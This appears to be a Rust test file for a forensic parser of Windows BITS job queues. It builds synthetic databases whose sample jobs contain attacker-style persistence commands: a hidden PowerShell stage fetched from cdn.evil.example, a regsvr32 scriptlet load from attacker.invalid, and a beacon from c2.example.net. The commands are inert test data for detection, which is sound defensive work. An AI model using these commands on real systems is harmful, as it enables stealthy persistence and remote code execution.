use std::{
    io::Write,
    path::Path,
    process::{Command, Stdio},
    sync::{Arc, atomic::AtomicBool},
};

use martyrdom_windows_bits::{
    ARTIFACT_TYPE_BITS_JOB, CollectingSink, InputMessage, ParseConfig, PluginError,
    bits::format_guid,
    ese::ESE_SIGNATURE,
    legacy::{
        FILE_DELIMITER_GUID, JOB_DELIMITER_SHORT, JOB_DELIMITER_WIN7, JOB_DELIMITER_XFER,
        LEGACY_HEADER_MAGIC_BE, LEGACY_QUEUE_HEADER_GUID,
    },
    parse_input,
    time::{FILETIME_UNIX_OFFSET_SECONDS, TICKS_PER_SECOND, filetime_to_rfc3339},
};
use serde_json::{Map, Value, json};
use tempfile::TempDir;

// ---------------------------------------------------------------------------
// Helpers to build realistic synthetic BITS blobs, ESE databases, and legacy qmgr files
// ---------------------------------------------------------------------------

fn unix_to_filetime(unix_secs: i64, subsec_100ns: u64) -> u64 {
    (((i128::from(unix_secs) + FILETIME_UNIX_OFFSET_SECONDS) * TICKS_PER_SECOND)
        + i128::from(subsec_100ns)) as u64
}

fn push_utf16le_counted(buf: &mut Vec<u8>, text: &str) {
    if text.is_empty() {
        // Length 1 with just NUL terminator, matching Windows CJob::Serialize empty strings.
        buf.extend_from_slice(&1u32.to_le_bytes());
        buf.extend_from_slice(&0u16.to_le_bytes());
        return;
    }
    let units: Vec<u16> = text.encode_utf16().chain(std::iter::once(0u16)).collect();
    buf.extend_from_slice(&(units.len() as u32).to_le_bytes());
    for u in units {
        buf.extend_from_slice(&u.to_le_bytes());
    }
}

#[allow(clippy::too_many_arguments)]
fn build_job_blob(
    job_type: u32,
    priority: u32,
    state: u32,
    job_id: [u8; 16],
    display_name: &str,
    description: &str,
    notify_cmd: &str,
    notify_args: &str,
    owner_sid: &str,
    notify_flags: u32,
    created_ft: u64,
    modified_ft: u64,
    completed_ft: u64,
    tail_files_guid: Option<[u8; 16]>,
) -> Vec<u8> {
    let mut blob = Vec::new();
    blob.extend_from_slice(&job_type.to_le_bytes());
    blob.extend_from_slice(&priority.to_le_bytes());
    blob.extend_from_slice(&state.to_le_bytes());
    blob.extend_from_slice(&0u32.to_le_bytes()); // file_index / reserved
    blob.extend_from_slice(&job_id);
    push_utf16le_counted(&mut blob, display_name);
    push_utf16le_counted(&mut blob, description);
    push_utf16le_counted(&mut blob, notify_cmd);
    push_utf16le_counted(&mut blob, notify_args);
    push_utf16le_counted(&mut blob, owner_sid);
    blob.extend_from_slice(&notify_flags.to_le_bytes());
    blob.extend_from_slice(&600u32.to_le_bytes()); // retry_delay
    blob.extend_from_slice(&1_209_600u32.to_le_bytes()); // no_progress_timeout
    blob.extend_from_slice(&created_ft.to_le_bytes());
    blob.extend_from_slice(&modified_ft.to_le_bytes());
    blob.extend_from_slice(&completed_ft.to_le_bytes());
    if let Some(files_guid) = tail_files_guid {
        blob.extend_from_slice(&[0u8; 8]); // padding / expiration
        blob.extend_from_slice(&files_guid);
    }
    blob
}

struct SyntheticFileSpec<'a> {
    local_path: &'a str,
    remote_url: &'a str,
    tmp_path: &'a str,
    bytes_total: u64,
    bytes_transferred: u64,
    volume_guid: Option<&'a str>,
}

fn build_files_blob(files: &[SyntheticFileSpec<'_>], include_count_prefix: bool) -> Vec<u8> {
    let mut blob = Vec::new();
    if include_count_prefix {
        blob.extend_from_slice(&(files.len() as u32).to_le_bytes());
    }
    for f in files {
        push_utf16le_counted(&mut blob, f.local_path);
        push_utf16le_counted(&mut blob, f.remote_url);
        push_utf16le_counted(&mut blob, f.tmp_path);
        blob.extend_from_slice(&f.bytes_total.to_le_bytes());
        blob.extend_from_slice(&f.bytes_transferred.to_le_bytes());
        blob.push(1u8); // completed flag byte
        if let Some(vol) = f.volume_guid {
            push_utf16le_counted(&mut blob, vol);
        }
    }
    blob
}

// ---------------------------------------------------------------------------
// Synthetic ESE Database Builder
// ---------------------------------------------------------------------------

struct EsePageBuilder {
    page_size: usize,
    header_size: usize,
    fdp_obj_id: u32,
    page_flags: u32,
    data: Vec<u8>,
    tags: Vec<(usize, usize, u8)>, // (offset_after_header, size, flags)
}

impl EsePageBuilder {
    fn new(page_size: usize, fdp_obj_id: u32, page_flags: u32, common_prefix: &[u8]) -> Self {
        let header_size = if page_size > 8192 { 80 } else { 40 };
        let mut builder = Self {
            page_size,
            header_size,
            fdp_obj_id,
            page_flags,
            data: Vec::new(),
            tags: Vec::new(),
        };
        // Tag 0: common key prefix (or empty).
        builder.push_tag(common_prefix, 0);
        builder
    }

    fn push_tag(&mut self, bytes: &[u8], flags: u8) {
        let off = self.data.len();
        self.data.extend_from_slice(bytes);
        self.tags.push((off, bytes.len(), flags));
    }

    fn push_leaf_node(&mut self, local_key: &[u8], value: &[u8], common_key_len: Option<u16>) {
        let mut node = Vec::new();
        let flags = if common_key_len.is_some() { 0x04u8 } else { 0u8 };
        if let Some(ck_len) = common_key_len {
            let first = if self.page_size > 8192 {
                ck_len | (u16::from(flags) << 13)
            } else {
                ck_len
            };
            node.extend_from_slice(&first.to_le_bytes());
            node.extend_from_slice(&(local_key.len() as u16).to_le_bytes());
        } else {
            let first = if self.page_size > 8192 {
                (local_key.len() as u16) | (u16::from(flags) << 13)
            } else {
                local_key.len() as u16
            };
            node.extend_from_slice(&first.to_le_bytes());
        }
        node.extend_from_slice(local_key);
        node.extend_from_slice(value);
        self.push_tag(&node, if self.page_size > 8192 { 0 } else { flags });
    }

    fn finish(self) -> Vec<u8> {
        let mut page = vec![0u8; self.page_size];
        page[0x18..0x1C].copy_from_slice(&self.fdp_obj_id.to_le_bytes());
        page[0x22..0x24].copy_from_slice(&(self.tags.len() as u16).to_le_bytes());
        page[0x24..0x28].copy_from_slice(&self.page_flags.to_le_bytes());

        let data_end = self.header_size + self.data.len();
        let tags_start = self.page_size - self.tags.len() * 4;
        assert!(data_end <= tags_start, "synthetic ESE page overflow");
        page[self.header_size..data_end].copy_from_slice(&self.data);

        for (i, (off, size, flags)) in self.tags.iter().enumerate() {
            let tag_pos = self.page_size - (i + 1) * 4;
            let (size_word, off_word) = if self.page_size <= 8192 {
                (*size as u16, (*off as u16) | (u16::from(*flags) << 13))
            } else {
                (*size as u16, *off as u16)
            };
            page[tag_pos..tag_pos + 2].copy_from_slice(&size_word.to_le_bytes());
            page[tag_pos + 2..tag_pos + 4].copy_from_slice(&off_word.to_le_bytes());
        }
        page
    }
}

fn build_msysobjects_record(
    objid_table: u32,
    obj_type: u16,
    id: u32,
    coltyp_or_pgno: u32,
    space_usage: u32,
    record_offset: u16,
    name: &str,
) -> Vec<u8> {
    let mut rec = Vec::new();
    // last_fixed = 9, last_var = 128, var_offset = 35 (4 header + 29 fixed + 2 null bitmap bytes)
    let var_offset: u16 = 35;
    rec.push(9u8);
    rec.push(128u8);
    rec.extend_from_slice(&var_offset.to_le_bytes());
    // Fixed cols 1..9:
    rec.extend_from_slice(&objid_table.to_le_bytes()); // 4..8
    rec.extend_from_slice(&obj_type.to_le_bytes()); // 8..10
    rec.extend_from_slice(&id.to_le_bytes()); // 10..14
    rec.extend_from_slice(&coltyp_or_pgno.to_le_bytes()); // 14..18
    rec.extend_from_slice(&space_usage.to_le_bytes()); // 18..22
    rec.extend_from_slice(&0u32.to_le_bytes()); // col 6 Flags 22..26
    rec.extend_from_slice(&0u32.to_le_bytes()); // col 7 PagesOrLocale 26..30
    rec.push(0u8); // col 8 RootFlag 30..31
    rec.extend_from_slice(&record_offset.to_le_bytes()); // col 9 RecordOffset 31..33
    // Fixed null bitmap (ceil(9/8) = 2 bytes, all non-null = 0)
    rec.extend_from_slice(&[0u8, 0u8]); // 33..35
    assert_eq!(rec.len(), var_offset as usize);
    // Variable col 128 (`Name`): 1 offset entry + bytes
    let name_bytes = name.as_bytes();
    rec.extend_from_slice(&(name_bytes.len() as u16).to_le_bytes());
    rec.extend_from_slice(name_bytes);
    rec
}

fn build_bits_table_record(id: [u8; 16], blob_payload: &[u8], separated_lid: Option<u32>) -> Vec<u8> {
    let mut rec = Vec::new();
    // Fixed col 1 = Id (16 bytes at offset 4..20), 1-byte null bitmap at 20..21 => var_offset = 21
    let var_offset: u16 = 21;
    rec.push(1u8); // last_fixed = 1
    rec.push(127u8); // no variable columns
    rec.extend_from_slice(&var_offset.to_le_bytes());
    rec.extend_from_slice(&id);
    rec.push(0u8); // col 1 is not null
    assert_eq!(rec.len(), var_offset as usize);

    // Tagged section (new record format): 1 tagged column (col 256 = Blob)
    // Header: col_id (256u16), offset_and_flags (4 | 0x4000 has_ext_flags)
    rec.extend_from_slice(&256u16.to_le_bytes());
    rec.extend_from_slice(&(4u16 | 0x4000).to_le_bytes());
    if let Some(lid) = separated_lid {
        rec.push(0x04u8); // TAGGED_FLAG_SEPARATED
        rec.extend_from_slice(&lid.to_le_bytes());
    } else {
        rec.push(0x01u8); // inline
        rec.extend_from_slice(blob_payload);
    }
    rec
}

fn build_synthetic_qmgr_ese(page_size: usize) -> Vec<u8> {
    let mut db = Vec::new();

    // Primary + shadow header pages (page 0 and page 1)
    let mut hdr = vec![0u8; page_size];
    hdr[4..8].copy_from_slice(&ESE_SIGNATURE.to_le_bytes());
    hdr[8..12].copy_from_slice(&0x0000_0620u32.to_le_bytes()); // format version
    hdr[12..16].copy_from_slice(&0u32.to_le_bytes()); // database file type
    hdr[0x34..0x38].copy_from_slice(&2u32.to_le_bytes()); // DirtyShutdown (realistic!)
    hdr[0xE8..0xEC].copy_from_slice(&0x0000_0014u32.to_le_bytes()); // format revision
    hdr[0xEC..0xF0].copy_from_slice(&(page_size as u32).to_le_bytes());
    db.extend_from_slice(&hdr);
    db.extend_from_slice(&hdr);

    // Page 1 (MSysObjects, FDP = 2): register Jobs (10, LV 11) and Files (12, LV 13)
    let table_leaf_flags = 0x0002 | 0x2000 | 0x8000;
    let lv_leaf_flags = 0x0002 | 0x0080 | 0x2000 | 0x8000;

    let mut cat = EsePageBuilder::new(page_size, 2, table_leaf_flags, &[]);
    let cat_rows = [
        build_msysobjects_record(10, 1, 10, 2, 0, 0, "Jobs"),
        build_msysobjects_record(10, 2, 1, 16, 16, 4, "Id"),
        build_msysobjects_record(10, 2, 256, 11, 0, 0, "Blob"),
        build_msysobjects_record(10, 4, 11, 3, 0, 0, "LV"),
        build_msysobjects_record(12, 1, 12, 4, 0, 0, "Files"),
        build_msysobjects_record(12, 2, 1, 16, 16, 4, "Id"),
        build_msysobjects_record(12, 2, 256, 11, 0, 0, "Blob"),
        build_msysobjects_record(12, 4, 13, 5, 0, 0, "LV"),
    ];
    for (idx, row) in cat_rows.iter().enumerate() {
        cat.push_leaf_node(&(idx as u32).to_be_bytes(), row, None);
    }
    db.extend_from_slice(&cat.finish());

    // Prepare Job 1 (persistence job, inline blob, direct Id match with Files)
    let job1_id: [u8; 16] = [
        0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88, 0x99, 0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0xff,
        0x01,
    ];
    let t_created_1 = unix_to_filetime(1_715_000_000, 1_234_567);
    let t_modified_1 = unix_to_filetime(1_715_000_120, 0);
    let t_completed_1 = unix_to_filetime(1_715_000_180, 0);
    let job1_blob = build_job_blob(
        0, // Download
        1, // High
        6, // Transferred
        job1_id,
        "WindowsUpdateHelper",
        "Suspicious BITS persistence job",
        r"C:\Windows\System32\cmd.exe",
        r"/c powershell.exe -NoP -W Hidden -File C:\ProgramData\stage.ps1",
        "S-1-5-21-3623811015-3361044348-30300820-1001",
        0x01,
        t_created_1,
        t_modified_1,
        t_completed_1,
        None,
    );
    let files1_blob = build_files_blob(
        &[SyntheticFileSpec {
            local_path: r"C:\ProgramData\stage.ps1",
            remote_url: "https://cdn.evil.example/payload/stage.ps1",
            tmp_path: r"C:\ProgramData\BIT4A21.tmp",
            bytes_total: 4096,
            bytes_transferred: 4096,
            volume_guid: Some(r"\\?\Volume{aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee}\"),
        }],
        true,
    );

    // Prepare Job 2 (separated Long Value blob split across 2 chunks using CommonKey prefix,
    // correlated via a distinct files_id GUID embedded in the tail of Jobs.Blob!)
    let job2_id: [u8; 16] = [
        0xa1, 0xb2, 0xc3, 0xd4, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07, 0x08, 0x09, 0x0a, 0x0b,
        0x0c,
    ];
    let job2_files_id: [u8; 16] = [
        0xfe, 0xed, 0xfa, 0xce, 0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88, 0x99, 0x00, 0xaa,
        0xbb,
    ];
    let t_created_2 = unix_to_filetime(1_715_100_000, 0);
    let t_modified_2 = unix_to_filetime(1_715_100_050, 0);
    let job2_blob = build_job_blob(
        1, // Upload
        2, // Normal
        0, // Queued
        job2_id,
        "TelemetryUpload",
        "",
        "",
        "",
        "S-1-5-18",
        0x00,
        t_created_2,
        t_modified_2,
        0, // not completed
        Some(job2_files_id),
    );
    let files2_blob = build_files_blob(
        &[SyntheticFileSpec {
            local_path: r"C:\Windows\Temp\diag.cab",
            remote_url: "https://telemetry.example.org/upload/diag.cab",
            tmp_path: r"C:\Windows\Temp\BIT9901.tmp",
            bytes_total: u64::MAX, // BG_SIZE_UNKNOWN -> null
            bytes_transferred: 1024,
            volume_guid: None,
        }],
        true,
    );

    // Page 2 (Jobs table, FDP = 10): Job 1 inline, Job 2 separated (LID = 7)
    let mut jobs_page = EsePageBuilder::new(page_size, 10, table_leaf_flags, &[]);
    jobs_page.push_leaf_node(&job1_id, &build_bits_table_record(job1_id, &job1_blob, None), None);
    jobs_page.push_leaf_node(&job2_id, &build_bits_table_record(job2_id, &[], Some(7)), None);
    db.extend_from_slice(&jobs_page.finish());

    // Page 3 (Jobs Long Value tree, FDP = 11): LID 7 split into 2 chunks using CommonKey prefix!
    let lid7_be = 7u32.to_be_bytes();
    let split_at = job2_blob.len() / 2;
    let mut jobs_lv_page = EsePageBuilder::new(page_size, 11, lv_leaf_flags, &lid7_be);
    let mut lv_header = Vec::new();
    lv_header.extend_from_slice(&1u32.to_le_bytes()); // ref_count
    lv_header.extend_from_slice(&(job2_blob.len() as u32).to_le_bytes()); // total_size
    jobs_lv_page.push_leaf_node(&lid7_be, &lv_header, None);
    // Chunk 0 using Tag 0 common key prefix (4-byte LID) + 4-byte local offset
    jobs_lv_page.push_leaf_node(&0u32.to_be_bytes(), &job2_blob[..split_at], Some(4));
    // Chunk 1 using Tag 0 common key prefix (4-byte LID) + 4-byte local offset
    jobs_lv_page.push_leaf_node(
        &(split_at as u32).to_be_bytes(),
        &job2_blob[split_at..],
        Some(4),
    );
    db.extend_from_slice(&jobs_lv_page.finish());

    // Page 4 (Files table, FDP = 12): Files for Job 1 and Job 2
    let mut files_page = EsePageBuilder::new(page_size, 12, table_leaf_flags, &[]);
    files_page.push_leaf_node(
        &job1_id,
        &build_bits_table_record(job1_id, &files1_blob, None),
        None,
    );
    files_page.push_leaf_node(
        &job2_files_id,
        &build_bits_table_record(job2_files_id, &files2_blob, None),
        None,
    );
    db.extend_from_slice(&files_page.finish());

    db
}

fn build_synthetic_legacy_qmgr0() -> Vec<u8> {
    let mut buf = Vec::new();
    buf.extend_from_slice(&LEGACY_QUEUE_HEADER_GUID);
    buf.extend_from_slice(&[0u8; 16]); // queue metadata padding

    // Job 1 using Win7 16-byte JOB_DELIMITER_WIN7 (35 76 C0 77 ...) + FILE_DELIMITER_GUID
    buf.extend_from_slice(&JOB_DELIMITER_WIN7);
    let job1_id: [u8; 16] = [
        0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07, 0x08, 0x09, 0x0a, 0x0b, 0x0c, 0x0d, 0x0e, 0x0f,
        0x10,
    ];
    let created = unix_to_filetime(1_580_000_000, 0);
    let modified = unix_to_filetime(1_580_000_060, 0);
    let completed = unix_to_filetime(1_580_000_120, 0);
    buf.extend_from_slice(&build_job_blob(
        0, // Download
        0, // Foreground
        7, // Acknowledged
        job1_id,
        "LegacyPersistJob",
        "Win7 persistence via BITS",
        r"C:\Windows\System32\regsvr32.exe",
        r"/s /n /u /i:http://attacker.invalid/backdoor.sct scrobj.dll",
        "S-1-5-21-100-200-300-500",
        0x03,
        created,
        modified,
        completed,
        None,
    ));
    buf.extend_from_slice(&FILE_DELIMITER_GUID);
    buf.extend_from_slice(&build_files_blob(
        &[SyntheticFileSpec {
            local_path: r"C:\Users\Public\drop.dll",
            remote_url: "http://attacker.invalid/drop.dll",
            tmp_path: r"C:\Users\Public\BIT001A.tmp",
            bytes_total: 8192,
            bytes_transferred: 8192,
            volume_guid: None,
        }],
        true,
    ));

    // Job 2 using 16-byte JOB_DELIMITER_XFER (63 59 5E 79 ...)
    buf.extend_from_slice(&JOB_DELIMITER_XFER);
    let job2_id: [u8; 16] = [
        0x21, 0x22, 0x23, 0x24, 0x25, 0x26, 0x27, 0x28, 0x29, 0x2a, 0x2b, 0x2c, 0x2d, 0x2e, 0x2f,
        0x30,
    ];
    buf.extend_from_slice(&build_job_blob(
        2, // UploadReply
        3, // Low
        4, // Error
        job2_id,
        "LegacyBenignJob",
        "",
        "",
        "",
        "S-1-5-18",
        0x00,
        unix_to_filetime(1_580_100_000, 0),
        unix_to_filetime(1_580_100_010, 0),
        0,
        None,
    ));
    buf.extend_from_slice(&build_files_blob(
        &[SyntheticFileSpec {
            local_path: r"C:\Windows\Temp\report.zip",
            remote_url: "https://updates.example.com/report.zip",
            tmp_path: r"C:\Windows\Temp\BIT7777.tmp",
            bytes_total: 2048,
            bytes_transferred: 512,
            volume_guid: None,
        }],
        true,
    ));

    buf
}

fn build_synthetic_legacy_qmgr1_short_marker() -> Vec<u8> {
    let mut buf = Vec::new();
    buf.extend_from_slice(&LEGACY_HEADER_MAGIC_BE);
    buf.extend_from_slice(&[0u8; 12]);
    buf.extend_from_slice(&JOB_DELIMITER_SHORT);
    let job_id: [u8; 16] = [
        0xaa, 0xbb, 0xcc, 0xdd, 0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88, 0x99, 0xaa, 0xbb,
        0xcc,
    ];
    buf.extend_from_slice(&build_job_blob(
        0,
        2,
        5, // TransientError
        job_id,
        "ShortMarkerJob",
        "",
        r"C:\Temp\beacon.exe",
        "--silent",
        "S-1-5-21-555-666-777-1000",
        0x01,
        unix_to_filetime(1_600_000_000, 0),
        unix_to_filetime(1_600_000_030, 0),
        0,
        None,
    ));
    buf.extend_from_slice(&build_files_blob(
        &[SyntheticFileSpec {
            local_path: r"C:\Temp\beacon.exe",
            remote_url: "https://c2.example.net/beacon.exe",
            tmp_path: "",
            bytes_total: 65_536,
            bytes_transferred: 32_768,
            volume_guid: None,
        }],
        true,
    ));
    buf
}

fn make_input(path: &Path, source_path: &str) -> InputMessage {
    let mut metadata = Map::new();
    metadata.insert("source_path".into(), json!(source_path));
    InputMessage {
        input_id: "inp-1".into(),
        object_id: Some(json!("obj-bits-1")),
        staged_path: path.to_path_buf(),
        companions: Vec::new(),
        metadata,
    }
}

// ---------------------------------------------------------------------------
// Integration Tests
// ---------------------------------------------------------------------------

#[test]
fn parses_modern_ese_qmgr_db_with_inline_and_separated_lv_and_persistence() {
    let dir = TempDir::new().unwrap();
    let db_path = dir.path().join("qmgr.db");
    std::fs::write(&db_path, build_synthetic_qmgr_ese(4096)).unwrap();

    let input = make_input(
        &db_path,
        "ProgramData/Microsoft/Network/Downloader/qmgr.db",
    );
    let mut sink = CollectingSink::default();
    let stats = parse_input(
        &input,
        ParseConfig::default(),
        Arc::new(AtomicBool::new(false)),
        &mut sink,
    )
    .unwrap();

    assert_eq!(stats.artifacts, 2);
    assert_eq!(stats.persistence_jobs, 1);
    assert_eq!(stats.warnings, 0);
    assert_eq!(sink.artifacts.len(), 2);

    // Job 1: Persistence job (inline Jobs.Blob + direct Files.Id correlation)
    let job1 = sink
        .artifacts
        .iter()
        .find(|a| a.attributes.get("job_name").and_then(Value::as_str) == Some("WindowsUpdateHelper"))
        .expect("persistence job missing");
    assert_eq!(job1.artifact_type, ARTIFACT_TYPE_BITS_JOB);
    assert_eq!(job1.category, "execution");
    assert_eq!(job1.sensitivity, "private");
    assert_eq!(
        job1.attributes.get("source_format").and_then(Value::as_str),
        Some("qmgr_ese")
    );
    assert_eq!(
        job1.attributes.get("job_type").and_then(Value::as_str),
        Some("Download")
    );
    assert_eq!(
        job1.attributes.get("priority").and_then(Value::as_str),
        Some("High")
    );
    assert_eq!(
        job1.attributes.get("job_state").and_then(Value::as_str),
        Some("Transferred")
    );
    assert_eq!(
        job1.attributes.get("owner_sid").and_then(Value::as_str),
        Some("S-1-5-21-3623811015-3361044348-30300820-1001")
    );
    assert_eq!(
        job1.attributes.get("notify_command").and_then(Value::as_str),
        Some(r"C:\Windows\System32\cmd.exe")
    );
    assert_eq!(
        job1.attributes.get("notify_args").and_then(Value::as_str),
        Some(r"/c powershell.exe -NoP -W Hidden -File C:\ProgramData\stage.ps1")
    );
    assert_eq!(
        job1.attributes
            .get("has_persistence_command")
            .and_then(Value::as_bool),
        Some(true)
    );
    assert_eq!(
        job1.attributes.get("remote_urls"),
        Some(&json!(["https://cdn.evil.example/payload/stage.ps1"]))
    );
    assert_eq!(
        job1.attributes.get("local_paths"),
        Some(&json!([r"C:\ProgramData\stage.ps1"]))
    );
    assert_eq!(
        job1.attributes.get("tmp_paths"),
        Some(&json!([r"C:\ProgramData\BIT4A21.tmp"]))
    );
    assert_eq!(
        job1.attributes.get("volume_guids"),
        Some(&json!([r"\\?\Volume{aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee}\"]))
    );
    assert_eq!(
        job1.attributes.get("bytes_transferred").and_then(Value::as_u64),
        Some(4096)
    );
    assert_eq!(
        job1.attributes.get("bytes_total").and_then(Value::as_u64),
        Some(4096)
    );
    assert_eq!(
        job1.timestamp.as_deref(),
        filetime_to_rfc3339(unix_to_filetime(1_715_000_000, 1_234_567)).as_deref()
    );
    assert_eq!(
        job1.attributes.get("completed_at").and_then(Value::as_str),
        filetime_to_rfc3339(unix_to_filetime(1_715_000_180, 0)).as_deref()
    );
    assert_eq!(job1.provenance.format, "qmgr_ese");
    assert_eq!(job1.provenance.sha256.len(), 64);

    // Job 2: Separated Long Value (reassembled across 2 prefix-compressed chunks) + tail GUID correlation
    let job2 = sink
        .artifacts
        .iter()
        .find(|a| a.attributes.get("job_name").and_then(Value::as_str) == Some("TelemetryUpload"))
        .expect("separated LV job missing");
    assert_eq!(
        job2.attributes.get("job_type").and_then(Value::as_str),
        Some("Upload")
    );
    assert_eq!(
        job2.attributes.get("job_state").and_then(Value::as_str),
        Some("Queued")
    );
    assert_eq!(
        job2.attributes
            .get("has_persistence_command")
            .and_then(Value::as_bool),
        Some(false)
    );
    assert_eq!(
        job2.attributes.get("remote_urls"),
        Some(&json!(["https://telemetry.example.org/upload/diag.cab"]))
    );
    assert_eq!(
        job2.attributes.get("local_paths"),
        Some(&json!([r"C:\Windows\Temp\diag.cab"]))
    );
    assert_eq!(job2.attributes.get("bytes_total"), Some(&Value::Null));
    assert_eq!(
        job2.attributes.get("bytes_transferred").and_then(Value::as_u64),
        Some(1024)
    );
    assert_eq!(job2.attributes.get("completed_at"), Some(&Value::Null));
}

#[test]
fn parses_large_page_16k_ese_qmgr_db() {
    let dir = TempDir::new().unwrap();
    let db_path = dir.path().join("qmgr.db");
    std::fs::write(&db_path, build_synthetic_qmgr_ese(16_384)).unwrap();

    let input = make_input(&db_path, "qmgr.db");
    let mut sink = CollectingSink::default();
    let stats = parse_input(
        &input,
        ParseConfig::default(),
        Arc::new(AtomicBool::new(false)),
        &mut sink,
    )
    .unwrap();

    assert_eq!(stats.artifacts, 2);
    assert_eq!(stats.persistence_jobs, 1);
}

#[test]
fn parses_legacy_qmgr0_and_qmgr1_queue_files() {
    let dir = TempDir::new().unwrap();

    // Test qmgr0.dat with E3 56 D6 2D header and 35 76 / 63 59 GUID delimiters
    let qmgr0_path = dir.path().join("qmgr0.dat");
    std::fs::write(&qmgr0_path, build_synthetic_legacy_qmgr0()).unwrap();
    let input0 = make_input(
        &qmgr0_path,
        "ProgramData/Microsoft/Network/Downloader/qmgr0.dat",
    );
    let mut sink0 = CollectingSink::default();
    let stats0 = parse_input(
        &input0,
        ParseConfig::default(),
        Arc::new(AtomicBool::new(false)),
        &mut sink0,
    )
    .unwrap();

    assert_eq!(stats0.artifacts, 2);
    assert_eq!(stats0.persistence_jobs, 1);

    let persist = &sink0.artifacts[0];
    assert_eq!(
        persist.attributes.get("source_format").and_then(Value::as_str),
        Some("qmgr_legacy")
    );
    assert_eq!(
        persist.attributes.get("job_name").and_then(Value::as_str),
        Some("LegacyPersistJob")
    );
    assert_eq!(
        persist.attributes.get("job_state").and_then(Value::as_str),
        Some("Acknowledged")
    );
    assert_eq!(
        persist
            .attributes
            .get("has_persistence_command")
            .and_then(Value::as_bool),
        Some(true)
    );
    assert_eq!(
        persist.attributes.get("notify_command").and_then(Value::as_str),
        Some(r"C:\Windows\System32\regsvr32.exe")
    );
    assert_eq!(
        persist.attributes.get("remote_urls"),
        Some(&json!(["http://attacker.invalid/drop.dll"]))
    );
    assert_eq!(
        persist.attributes.get("local_paths"),
        Some(&json!([r"C:\Users\Public\drop.dll"]))
    );
    assert_eq!(
        persist.attributes.get("owner_sid").and_then(Value::as_str),
        Some("S-1-5-21-100-200-300-500")
    );

    let benign = &sink0.artifacts[1];
    assert_eq!(
        benign.attributes.get("job_name").and_then(Value::as_str),
        Some("LegacyBenignJob")
    );
    assert_eq!(
        benign.attributes.get("job_type").and_then(Value::as_str),
        Some("UploadReply")
    );
    assert_eq!(
        benign
            .attributes
            .get("has_persistence_command")
            .and_then(Value::as_bool),
        Some(false)
    );
    assert_eq!(
        benign.attributes.get("bytes_transferred").and_then(Value::as_u64),
        Some(512)
    );

    // Test qmgr1.dat with 0x50670000 header and 75 73 75 75 short marker
    let qmgr1_path = dir.path().join("qmgr1.dat");
    std::fs::write(&qmgr1_path, build_synthetic_legacy_qmgr1_short_marker()).unwrap();
    let input1 = make_input(&qmgr1_path, "qmgr1.dat");
    let mut sink1 = CollectingSink::default();
    let stats1 = parse_input(
        &input1,
        ParseConfig::default(),
        Arc::new(AtomicBool::new(false)),
        &mut sink1,
    )
    .unwrap();

    assert_eq!(stats1.artifacts, 1);
    assert_eq!(stats1.persistence_jobs, 1);
    assert_eq!(
        sink1.artifacts[0]
            .attributes
            .get("job_state")
            .and_then(Value::as_str),
        Some("TransientError")
    );
    assert_eq!(
        sink1.artifacts[0]
            .attributes
            .get("notify_command")
            .and_then(Value::as_str),
        Some(r"C:\Temp\beacon.exe")
    );
}

#[test]
fn rejects_malformed_and_truncated_inputs() {
    let dir = TempDir::new().unwrap();

    // 1. Random garbage bytes
    let garbage_path = dir.path().join("qmgr.db");
    std::fs::write(&garbage_path, b"not a valid bits database at all 12345").unwrap();
    let mut sink = CollectingSink::default();
    let err = parse_input(
        &make_input(&garbage_path, "qmgr.db"),
        ParseConfig::default(),
        Arc::new(AtomicBool::new(false)),
        &mut sink,
    )
    .unwrap_err();
    assert!(matches!(err, PluginError::Malformed(_)));

    // 2. Truncated ESE header (valid magic, too short)
    let trunc_ese = dir.path().join("trunc_qmgr.db");
    let mut bad_ese = vec![0u8; 64];
    bad_ese[4..8].copy_from_slice(&ESE_SIGNATURE.to_le_bytes());
    std::fs::write(&trunc_ese, &bad_ese).unwrap();
    let err = parse_input(
        &make_input(&trunc_ese, "qmgr.db"),
        ParseConfig::default(),
        Arc::new(AtomicBool::new(false)),
        &mut sink,
    )
    .unwrap_err();
    assert!(matches!(err, PluginError::Malformed(_)));

    // 3. Invalid ESE page size
    let bad_pagesize = dir.path().join("bad_ps_qmgr.db");
    let mut ps_ese = vec![0u8; 8192];
    ps_ese[4..8].copy_from_slice(&ESE_SIGNATURE.to_le_bytes());
    ps_ese[8..12].copy_from_slice(&0x0620u32.to_le_bytes());
    ps_ese[0xEC..0xF0].copy_from_slice(&1337u32.to_le_bytes());
    std::fs::write(&bad_pagesize, &ps_ese).unwrap();
    let err = parse_input(
        &make_input(&bad_pagesize, "qmgr.db"),
        ParseConfig::default(),
        Arc::new(AtomicBool::new(false)),
        &mut sink,
    )
    .unwrap_err();
    assert!(matches!(err, PluginError::Malformed(_)));

    // 4. Truncated legacy qmgr0.dat (< 16 bytes)
    let trunc_legacy = dir.path().join("qmgr0.dat");
    std::fs::write(&trunc_legacy, &LEGACY_QUEUE_HEADER_GUID[..8]).unwrap();
    let err = parse_input(
        &make_input(&trunc_legacy, "qmgr0.dat"),
        ParseConfig::default(),
        Arc::new(AtomicBool::new(false)),
        &mut sink,
    )
    .unwrap_err();
    assert!(matches!(err, PluginError::Malformed(_)));
}

#[cfg(unix)]
#[test]
fn rejects_symlink_staged_input() {
    use std::os::unix::fs::symlink;

    let dir = TempDir::new().unwrap();
    let real_db = dir.path().join("real_qmgr.db");
    std::fs::write(&real_db, build_synthetic_qmgr_ese(4096)).unwrap();

    let link_path = dir.path().join("qmgr.db");
    symlink(&real_db, &link_path).unwrap();

    let mut sink = CollectingSink::default();
    let err = parse_input(
        &make_input(&link_path, "qmgr.db"),
        ParseConfig::default(),
        Arc::new(AtomicBool::new(false)),
        &mut sink,
    )
    .unwrap_err();
    assert!(matches!(err, PluginError::UnsupportedInput(_)));
}

#[test]
fn honors_cancellation_flag() {
    let dir = TempDir::new().unwrap();
    let db_path = dir.path().join("qmgr.db");
    std::fs::write(&db_path, build_synthetic_qmgr_ese(4096)).unwrap();

    let cancelled = Arc::new(AtomicBool::new(true));
    let mut sink = CollectingSink::default();
    let err = parse_input(
        &make_input(&db_path, "qmgr.db"),
        ParseConfig::default(),
        cancelled,
        &mut sink,
    )
    .unwrap_err();
